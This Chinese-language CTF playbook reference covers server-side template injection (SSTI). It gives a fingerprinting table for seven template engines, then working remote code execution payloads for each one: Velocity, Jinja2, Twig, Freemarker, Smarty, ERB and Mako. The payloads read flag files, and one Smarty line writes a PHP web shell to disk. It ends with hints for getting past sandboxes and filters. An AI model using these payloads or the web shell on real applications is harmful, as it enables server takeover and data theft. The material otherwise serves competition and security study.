> 来源: skills/ctf-playbook/references/ssti-matrix.md（2026-11-17 迁入 deskb 知识通道）
> 检索: `deskb.py doc SSTI指纹与payload矩阵`

# 模板引擎 SSTI:指纹 + payload 矩阵(实战教训)

教训:只会 Jinja2 payload 时,Velocity 站点会卡死。**先指纹,后 payload**。

## 第一步:指纹(错误信息 + 算术探针)

| 探针 | Jinja2 | Twig | Velocity | Freemarker | Smarty | ERB | Mako |
|---|---|---|---|---|---|---|---|
| `${7*7}` | 原样 | 49 | 49 | 49 | 原样 | 原样 | 49 |
| `{{7*7}}` | 49 | 原样 | 原样 | 原样 | 原样 | 原样 | 原样 |
| `#{7*7}` | 原样 | 原样 | 原样 | 原样 | 原样 | 49(Ruby 注释也吞) | 原样 |
| `{{7*'7'}}` | 7777777 | 0(int) | 报错 | 报错 | - | - | - |
| `#set($x=7)${x*7}` | 原样 | 原样 | 49 | 原样 | 原样 | 原样 | 原样 |
| 报错关键字 | Jinja2/Twig 栈 | Twig | Velocity/ParseError | FreeMarker | Smarty | Ruby/ERB | Mako |

错误页/响应头(X-Powered-By、Server、异常类名)往往直接给答案。

## 第二步:payload(每引擎一条起手 RCE/读文件)

**Velocity**(实证,Java):
```
#set($e="exp")#set($a=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("cat /flag*"))
#foreach($i in $a.toString().split("\n"))$i#end
```
(或 `java.lang.ProcessBuilder` 起进程;输出重定向到 web 目录再读)

**Jinja2**(Python):
```
{{ cycler.__init__.__globals__.os.popen("cat /flag*").read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}  # 找 subprocess/os 包装
```

**Twig**(PHP):
```
{{ ['cat /flag*'] | filter('system') }}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("cat /flag*")}}
```

**Freemarker**(Java):
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag*")}
```

**Smarty**(PHP):
```
{system('cat /flag*')}   {Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET['c']);?>",self::clearConfig())}
```

**ERB**(Ruby):
```
<%= `cat /flag*` %>   <%= system("cat /flag*") %>
```

**Mako**(Python):
```
<% import os %>${os.popen("cat /flag*").read()}
```

## 第三步:沙箱绕过提示
- 白名单 charset → 参 battle-recipes §jail(f-string 字符生成 + walrus 计时 oracle)
- 引擎宏限制 → `.getClass().forName` / `?new()` / `filter()` 回调族
- Java 侧 `Runtime` 被滤 → `ProcessBuilder`、`ScriptEngineManager`、JNDI
